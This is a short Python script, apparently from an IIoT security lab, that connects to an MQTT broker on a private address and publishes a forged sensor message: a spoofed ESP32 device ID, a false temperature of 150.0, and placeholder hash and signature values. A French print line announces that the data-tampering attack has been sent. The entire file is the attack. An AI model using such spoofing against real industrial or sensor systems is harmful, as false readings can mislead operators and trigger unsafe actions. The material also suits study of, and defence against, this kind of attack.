import paho.mqtt.client as mqtt
import json, time

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
client.connect("192.168.100.82", 1883)

message = {
    "device_id" : "ESP32_SENSOR_A1B2",
    "temp"      : 150.0,
    "humidity"  : 0,
    "timestamp" : int(time.time()),
    "hash"      : "hash_simple",
    "signature" : "sig_simple"
}

client.publish("iiot/sensors/data", json.dumps(message))
print("Attaque Data Tampering envoyée !")
client.disconnect()
